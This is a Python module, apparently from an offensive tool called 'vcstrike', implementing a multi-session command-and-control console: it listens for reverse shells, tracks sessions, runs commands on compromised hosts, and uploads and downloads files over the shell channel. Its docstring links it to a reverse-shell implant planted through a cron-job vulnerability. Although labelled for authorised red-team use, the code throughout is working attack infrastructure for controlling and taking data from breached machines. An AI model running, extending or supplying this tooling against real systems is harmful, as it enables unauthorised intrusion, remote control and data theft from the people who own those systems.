"""Multi-session C2 (authorized red-team use): reverse-shell listeners, session management, interaction, and file transfer.

Scope: this is a session manager/command dispatcher (similar to Metasploit multi/handler
+ sessions), not a covert implant framework—it does not implement beacon heartbeats, startup persistence,
traffic obfuscation, or antivirus evasion. The implant side is a standard Bash/Python reverse shell (triggered by
the CVE-2026-59310 cron job); it does not reconnect automatically. Reconnect = replant (see plant_revshell).

I/O model (matching the raw-shell loop behavior of the original PoC):
    Each session has a continuous reader thread. Output enters Session.buffer in real time as a raw stream
    (only ANSI escape sequences are stripped and newlines normalized), ready for the interactive client—without
    "chunked waiting." Commands are not echoed locally after sending (the remote PTY echoes them).

Usage (CLI):
    python -m vcstrike listen --ports 4444,8443
    python -m vcstrike revshell <host> --lhost <ip> --lport 4444

REPL commands (all use a session ID)：help / sessions / listeners / use <id> / back /
    close <id> / exec <id> <cmd> / upload <id> <local> <remote> /
    download <id> <remote> <local> / exit
    In session passthrough mode, other input is forwarded to the shell; exit returns to c2>, and top-level exit closes the console.
    Command names are reserved; to execute a command with the same name on the target, use exec <id> <cmd>.
"""
import base64
import hashlib
import os
import re
import shlex
import socket
import threading
import time

from . import logutil

# ANSI escape sequences: CSI (color/cursor), OSC (window title, etc.), keyboard mode/reset
ANSI_RE = re.compile(
    r"\x1b\[[0-9;?]*[A-Za-z]"
    r"|\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)?"
    r"|\x1b[=>#c]")


def strip_ansi(text):
    """Strip ANSI escapes and normalize newlines（\r\n / \r → \n）。"""
    text = ANSI_RE.sub("", text)
    return text.replace("\r\n", "\n").replace("\r", "\n")


class Session:
    _next_id = 1
    _next_lock = threading.Lock()

    def __init__(self, conn, addr, on_log=lambda s: None):
        with Session._next_lock:
            self.id = Session._next_id
            Session._next_id += 1
        self.conn = conn
        self.addr = "%s:%d" % addr
        self.created = time.strftime("%H:%M:%S")
        self.last_seen = time.time()
        self.alive = True
        self._log = on_log
        self._send_lock = threading.Lock()
        self._buf_lock = threading.Lock()
        self._consume_lock = threading.Lock()   # Serialize wait-and-consume operations
        self.feed_paused = False                # Pause the GUI live stream during transfer/collection
        self.buffer = ""                        # Accumulated output (ANSI stripped)
        self._pos = 0                           # Consumption cursor
        self.name = ""
        self.conn.settimeout(0.3)
        threading.Thread(target=self._reader, daemon=True).start()

    def _reader(self):
        """Continuous reader thread: output enters the buffer as a real-time raw stream (equivalent to nc behavior)."""
        while self.alive:
            try:
                d = self.conn.recv(65536)
            except socket.timeout:
                continue
            except OSError:
                break
            if not d:
                break
            text = strip_ansi(d.decode("utf-8", "replace"))
            with self._buf_lock:
                self.buffer += text
                self.last_seen = time.time()
            logutil.raw("[session #%d output] %s" % (self.id, text))
        self.alive = False
        self._log("[i] Session #%d connection closed" % self.id)

    def send_line(self, cmd):
        with self._send_lock:
            self.conn.sendall(cmd.encode() + b"\n")
            self.last_seen = time.time()

    # ---- Output consumption ----
    def output_len(self):
        with self._buf_lock:
            return len(self.buffer)

    def pending_output(self):
        with self._buf_lock:
            return self.buffer[self._pos:]

    def take_output(self):
        """Return all output since the last consumption point (live-stream consumer)."""
        with self._buf_lock:
            out = self.buffer[self._pos:]
            self._pos = len(self.buffer)
            return out

    def wait_new_output(self, baseline, quiet=0.8, maxwait=10):
        """Block until the buffer has content after baseline and remains quiet for quiet seconds.

        Commands with no output (such as cd) return False after quiet seconds instead of waiting for maxwait.
        """
        deadline = time.time() + maxwait
        last_size = self.output_len()
        last_change = time.time()
        while time.time() < deadline:
            size = self.output_len()
            if size != last_size:
                last_size = size
                last_change = time.time()
            elif time.time() - last_change >= quiet:
                return size > baseline
            if not self.alive and self.output_len() <= baseline:
                return False
            time.sleep(0.05)
        return self.output_len() > baseline

    def probe(self):
        """Liveness probe."""
        try:
            with self._consume_lock:
                base = self.output_len()
                self.send_line("")
                self.wait_new_output(base, quiet=0.5, maxwait=3)
            return self.alive
        except OSError:
            self.alive = False
            return False

    def close(self):
        self.alive = False
        try:
            self.conn.close()
        except Exception:
            pass


class SessionManager:
    """Listener and session registry. Thread-safe."""

    def __init__(self, log=lambda s: None):
        self.sessions = {}
        self._lock = threading.Lock()
        self.listeners = []          # [(port, srv_sock)]
        self._log = log
        self.on_new_session = None   # callback(session) — GUI hook

    # ---- Listeners ----
    def add_listener(self, port):
        if any(p == port for p, _ in self.listeners):
            self._log("[i] Port %d is already listening (duplicate request ignored)" % port)
            return port
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind(("0.0.0.0", port))
        srv.listen(8)
        self.listeners.append((port, srv))
        threading.Thread(target=self._accept_loop, args=(port, srv),
                         daemon=True).start()
        self._log("[+] Listening on 0.0.0.0:%d (waiting for callback)" % port)
        return port

    def _accept_loop(self, port, srv):
        srv.settimeout(None)
        while True:
            try:
                conn, addr = srv.accept()
            except OSError:
                return
            sess = Session(conn, addr, on_log=self._log)
            with self._lock:
                self.sessions[sess.id] = sess
            self._log("[+] New session #%d from %s (port %d)" % (sess.id, sess.addr, port))
            self._prune_duplicates(sess)
            if self.on_new_session:
                try:
                    self.on_new_session(sess)
                except Exception:
                    pass

    def _prune_duplicates(self, sess):
        """Automatically close older live sessions from the same source IP, retaining only the newest.

        Scenario: a persistent cron job planted by an older version reconnects every minute and fills the session table;
        retaining only the newest session per source turns residual cron reconnects into harmless noise.
        """
        ip = sess.addr.rsplit(":", 1)[0]
        with self._lock:
            olds = [s for s in self.sessions.values()
                    if s.id != sess.id and s.alive
                    and s.addr.rsplit(":", 1)[0] == ip]
        for s in olds:
            s.close()
            with self._lock:
                self.sessions.pop(s.id, None)
            self._log("[i] Older session #%d from the same source (%s) closed automatically; retained newest #%d"
                      % (s.id, s.addr, sess.id))

    # ---- Session operations ----
    def get(self, sid):
        with self._lock:
            return self.sessions.get(sid)

    def list_sessions(self):
        with self._lock:
            return list(self.sessions.values())

    def exec(self, sid, cmd, timeout=10, quiet=0.8):
        """Execute a command and collect output (consuming; GUI live stream pauses automatically during transfer operations)."""
        s = self.get(sid)
        if not s or not s.alive:
            raise RuntimeError("Session #%s does not exist or is disconnected" % sid)
        with s._consume_lock:
            base = s.output_len()
            s.send_line(cmd)
            s.wait_new_output(base, quiet=quiet, maxwait=timeout)
            return s.take_output()

    def close(self, sid):
        s = self.get(sid)
        if s:
            s.close()
            with self._lock:
                self.sessions.pop(sid, None)
            self._log("[i] Session #%d closed" % sid)

    # ---- File transfer (base64 chunks over the shell channel; pause live streaming to prevent competing reads) ----
    def upload(self, sid, local, remote, chunk=8192, progress=None):
        s = self.get(sid)
        if not s or not s.alive:
            raise RuntimeError("Session #%s does not exist or is disconnected" % sid)
        with s._consume_lock:
            s.feed_paused = True
            try:
                with open(local, "rb") as f:
                    data = f.read()
                total = max(1, (len(data) + chunk - 1) // chunk)
                rq = "'%s'" % remote.replace("'", "'\\''")   # Safely quote the remote path
                self._raw(s, "rm -f -- %s" % rq, quiet=0.4)
                for i in range(0, len(data), chunk):
                    b64 = base64.b64encode(data[i:i + chunk]).decode()
                    self._raw(s, "printf %%s %s | base64 -d >> %s" % (b64, rq),
                              quiet=0.4)
                    if progress:
                        progress(i // chunk + 1, total)
                out = self._raw(s, "md5sum %s" % rq, quiet=1.0, maxwait=15)
                local_md5 = hashlib.md5(data).hexdigest()
                m = re.search(r"([0-9a-f]{32})", out)
                if not m or m.group(1) != local_md5:
                    raise RuntimeError(
                        "Upload verification failed (remote MD5 mismatch): %s" % out.strip()[:120])
                return "Upload complete; MD5 verified (%s)" % local_md5
            finally:
                s.feed_paused = False

    def download(self, sid, remote, local, timeout=60):
        s = self.get(sid)
        if not s or not s.alive:
            raise RuntimeError("Session #%s does not exist or is disconnected" % sid)
        with s._consume_lock:
            s.feed_paused = True
            try:
                rq = "'%s'" % remote.replace("'", "'\\''")
                out = self._raw(s, "base64 -w0 %s 2>&1" % rq, quiet=2.0,
                                maxwait=timeout)
                lines = [ln.strip() for ln in out.splitlines() if ln.strip()]
                cand = ""
                for ln in reversed(lines):
                    if all(c in "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
                           "abcdefghijklmnopqrstuvwxyz0123456789+/=" for c in ln):
                        cand = ln
                        break
                if not cand:
                    raise RuntimeError("No valid base64 output received: %s" % out[:200])
                try:
                    data = base64.b64decode(cand, validate=True)
                except Exception as e:
                    raise RuntimeError(
                        "Base64 decoding failed (output may be truncated; gzip large files first or increase the timeout): %s"
                        % e)
                os.makedirs(os.path.dirname(os.path.abspath(local)), exist_ok=True)
                with open(local, "wb") as f:
                    f.write(data)
                return "Saved %s (%d bytes)" % (local, len(data))
            finally:
                s.feed_paused = False

    def _raw(self, s, cmd, quiet=0.8, maxwait=10):
        """Internal exec implementation: no locking (caller holds consume_lock)."""
        base = s.output_len()
        s.send_line(cmd)
        s.wait_new_output(base, quiet=quiet, maxwait=maxwait)
        return s.take_output()

    def shutdown(self):
        for _p, srv in self.listeners:
            try:
                srv.close()
            except Exception:
                pass
        for s in self.list_sessions():
            s.close()


HELP_TEXT = """\
Available commands (command names are reserved; use exec <id> ... to run the same shell command in a session):
  help                            Show this help
  sessions                        List sessions
  listeners                       Show listening ports
  use <id> / back                 Enter/leave session passthrough (raw shell)
  exec <id> <cmd...>              Execute a command in a session and collect output
  upload <id> <local> <remote>    Upload (automatic MD5 verification; quote paths containing spaces)
  download <id> <remote> <local>  Download (base64 validation; gzip large files first)
  close <id>                      Close a session
  exit                            Return to c2> from session passthrough; exit the console at top level
Note: session output is a raw stream (ANSI color codes stripped); commands with no output for a long time are
      returned early after a quiet-period check; each download read is timeout-limited, so compress very large files first.
"""


def interactive_loop(mgr, stdin=None):
    """CLI console."""
    print(HELP_TEXT)
    cur = None
    while True:
        try:
            prompt = "session#%d> " % cur.id if cur else "c2> "
            line = input(prompt).strip()
        except (EOFError, KeyboardInterrupt):
            print()
            break
        if not line:
            continue
        parts = line.split()
        cmd = parts[0].lower()
        if cmd in ("exit", "quit"):
            if cur is not None and cmd == "exit":
                cur = None
                print("[i] Returned to the c2> console (use back before exiting the entire console)")
                continue
            break
        elif cmd == "help":
            print(HELP_TEXT)
        elif cmd == "sessions":
            for s in mgr.list_sessions():
                print("  #%d  %-22s created %s  %s" %
                      (s.id, s.addr, s.created, "active" if s.alive else "disconnected"))
        elif cmd == "listeners":
            for p, _ in mgr.listeners:
                print("  :%d" % p)
        elif cmd == "use":
            try:
                s = mgr.get(int(parts[1]))
                if not s:
                    print("[-] No such session")
                else:
                    cur = s
            except (IndexError, ValueError):
                print("[-] Usage: use <id>")
        elif cmd == "back":
            cur = None
        elif cmd == "close":
            try:
                mgr.close(int(parts[1]))
            except (IndexError, ValueError):
                print("[-] Usage: close <id>")
        elif cmd == "exec":
            try:
                sid = int(parts[1])
                rest = line.split(None, 2)[2]
            except (IndexError, ValueError):
                print("[-] Usage: exec <id> <cmd>")
                continue
            try:
                print(mgr.exec(sid, rest))
            except (RuntimeError, OSError) as e:
                print("[-] %s" % e)
        elif cmd == "upload":
            try:
                sid = int(parts[1])
                toks = shlex.split(line.split(None, 3)[3])
                local, remote = toks[0], toks[1]
            except (IndexError, ValueError):
                print("[-] Usage: upload <id> <local> <remote> (quote paths containing spaces)")
                continue
            try:
                mgr.upload(sid, local, remote,
                           progress=lambda i, t: print("  [%.0f%%]" % (i * 100.0 / t)))
            except (RuntimeError, OSError) as e:
                print("[-] %s" % e)
        elif cmd == "download":
            try:
                sid = int(parts[1])
                toks = shlex.split(line.split(None, 3)[3])
                remote, local = toks[0], toks[1]
            except (IndexError, ValueError):
                print("[-] Usage: download <id> <remote> <local> (quote paths containing spaces)")
                continue
            try:
                print(mgr.download(sid, remote, local))
            except (RuntimeError, OSError) as e:
                print("[-] %s" % e)
        elif cur is not None:
            # Session passthrough mode (top-level reserved words handled above)
            try:
                out = mgr.exec(cur.id, line)
            except (RuntimeError, OSError) as e:
                print("[-] %s" % e)
                if not cur.alive:
                    print("[!] Session disconnected")
                    cur = None
                continue
            print(out, end="" if out.endswith("\n") else "\n")
            if not cur.alive:
                print("[!] Session disconnected")
                cur = None
        else:
            print("[-] Unknown command (see help)")
